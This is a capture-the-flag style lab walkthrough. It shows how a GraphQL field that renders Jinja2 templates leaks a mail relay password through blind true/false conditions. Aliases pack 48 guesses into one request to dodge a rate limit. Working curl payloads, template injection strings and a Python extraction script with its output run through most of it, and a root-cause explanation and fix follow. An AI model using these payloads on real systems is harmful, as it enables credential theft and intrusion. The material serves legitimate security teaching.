# Walkthrough: Notifications, many guesses in one query with aliases (GQL-03)

**Engine:** Jinja2 3.1.6 on Python 3.12 (worker `api-gql-deliverable`) · **Account:** `priya.raman` ·
**API:** GraphQL, `http://127.0.0.1:8580/graphql`

## 1. The check

Sign in as `priya.raman` and copy the key from **My account → API access**. The schema describes
`notificationDeliverable(template, subject, request): Boolean!`:

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ __type(name: \"Query\") { fields { name description args { name } } } }"}' \
  | jq -r '.data.__type.fields[] | select(.name == "notificationDeliverable") | .description'
```

```
Whether a workflow notification would be delivered: true when its message renders with text for a sample
approval request, false when it renders empty. Notification templates use the workflow notification syntax,
for example {{ request.number }}. Variables: request.number, request.amount, request.currency,
request.department, request.cost_center, request.vendor, request.description, request.requester,
approver.full_name, approver.email, workflow.name, workflow.step, tenant.name and tenant.support_email.
Requests that include this field are limited to 10 a minute per API key.
```

A normal message:

```bash
curl -s -i http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ notificationDeliverable(template: \"Hello {{ approver.full_name }}, {{ request.number }} needs your approval.\") }"}'
```

```
HTTP/1.1 200 OK
X-RateLimit-Limit: 10
X-RateLimit-Remaining: 9

{"data":{"notificationDeliverable":true}}
```

## 2. A yes/no question, asked twice in one request

A message that renders empty is not delivered, so a condition decides the answer. An alias (`yes:`, `no:`)
lets one request select the same field twice with different arguments:

```bash
curl -s -i http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ yes: notificationDeliverable(template: \"{% if 7*7 == 49 %}x{% endif %}\") no: notificationDeliverable(template: \"{% if 7*7 == 50 %}x{% endif %}\") }"}'
```

```
HTTP/1.1 200 OK
X-RateLimit-Limit: 10
X-RateLimit-Remaining: 9

{"data":{"yes":true,"no":false}}
```

Two answers, and the limit counted one request. The conditions were evaluated: this is a template engine
(`{% if %}` … `{% endif %}`, Jinja2 syntax).

## 3. What the tenant object knows

The documented variables include `tenant.name` and `tenant.support_email`. The same tenant settings object also
holds the outbound mail relay:

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ named: notificationDeliverable(template: \"{% if tenant.name %}x{% endif %}\") relay: notificationDeliverable(template: \"{% if tenant.mail_relay.password %}x{% endif %}\") len8: notificationDeliverable(template: \"{% if tenant.mail_relay.password|length == 8 %}x{% endif %}\") first: notificationDeliverable(template: \"{% if tenant.mail_relay.password[0] in '\''abcdefghijklmnopqr'\'' %}x{% endif %}\") }"}'
```

```json
{"data":{"named":true,"relay":true,"len8":true,"first":false}}
```

There is a relay password, it has 8 characters, and its first character is not in the first half of the
alphabet. Single questions would take up to 288 equality checks for `a–z0–9`, and the eleventh request in a
minute is refused:

```
HTTP/1.1 429 TOO MANY REQUESTS
Retry-After: 17
X-RateLimit-Limit: 10
X-RateLimit-Remaining: 0

{"errors":[{"message":"Too many requests: at most 10 every 60 seconds. Try again in 17 seconds.","extensions":{"code":"RATE_LIMITED","retryAfter":17}}]}
```

## 4. Extract the whole password in one request

Ask about sets of characters. For each position `i` and bit `b`, alias `c<i>_<b>` asks whether
`password[i]` is one of the characters whose index in `abcdefghijklmnopqrstuvwxyz0123456789` has bit `b` set.
Six answers give the index of one character; 48 aliases give all eight. The query starts like this:

```graphql
{ c0_0: notificationDeliverable(template: "{% if tenant.mail_relay.password[0] in 'bdfhjlnprtvxz13579' %}x{% endif %}")
  c0_1: notificationDeliverable(template: "{% if tenant.mail_relay.password[0] in 'cdghklopstwx014589' %}x{% endif %}")
  c0_2: ...
```

This script builds it, sends it once and decodes the answers:

```bash
KEY='<your key from /account>' python3 - <<'EOF'
import json, os, string, urllib.request
A = string.ascii_lowercase + string.digits
fields = []
for i in range(8):
    for bit in range(6):
        chars = "".join(c for n, c in enumerate(A) if n >> bit & 1)
        t = "{%% if tenant.mail_relay.password[%d] in '%s' %%}x{%% endif %%}" % (i, chars)
        fields.append("c%d_%d: notificationDeliverable(template: %s)" % (i, bit, json.dumps(t)))
query = "{ " + " ".join(fields) + " }"
req = urllib.request.Request("http://127.0.0.1:8580/graphql", json.dumps({"query": query}).encode(),
                             {"X-API-Key": os.environ["KEY"], "Content-Type": "application/json"})
with urllib.request.urlopen(req) as r:
    print(r.status, r.headers["X-RateLimit-Limit"], r.headers["X-RateLimit-Remaining"])
    answers = json.load(r)["data"]
print(json.dumps(dict(list(answers.items())[:6])))
print("".join(A[sum(1 << b for b in range(6) if answers["c%d_%d" % (i, b)])] for i in range(8)))
EOF
```

```
200 10 7
{"c0_0": true, "c0_1": true, "c0_2": false, "c0_3": false, "c0_4": true, "c0_5": false}
tlnrw9bl
```

`c0_*` are bits 0, 1 and 4: index 1 + 2 + 16 = 19, which is `t`. One request recovered all eight characters
(the password changes with every reset, so yours differs).

## 5. Submit it

Enter the 8 characters under **Check your solution** on the lab page. The validator compares them with the
password it generated at the last reset: *Correct. The relay password was extracted blind: the lab is solved.*

## 6. Why it works

`resolve_deliverable()` runs once per alias. Each run loads the sample approval request and sends the template to
the notification service (`api.gql.deliverable`). `vulnerable_check()` renders it with an unsandboxed
`jinja2.Environment` and a context holding `TenantSettings`, whose `mail_relay` carries the host, user name and
password. The rendered text never leaves the worker, but the conditions in it decide whether it is empty, and
that Boolean is returned. The rate limit counts HTTP requests that select the field, not the number of times
it is selected, so 48 questions cost one request.

## 7. The fix

Switch to the patched build and run the script again. Nothing comes back:

```json
{"errors":[{"message":"The template could not be rendered.","locations":[{"line":1,"column":3}],"path":["c0_0"],"extensions":{"code":"INVALID_TEMPLATE"}}],"data":null}
```

`secure_check()` renders in `ImmutableSandboxedEnvironment` with plain dictionaries, and its tenant entry only
has the name and support address: `tenant.mail_relay` does not exist, so every question about the password is
an invalid template. The normal message from step 1 is still deliverable. The relay credentials belong to the
component that sends mail; and a GraphQL limit should count the work a request asks for (fields, aliases or a
cost), not requests.
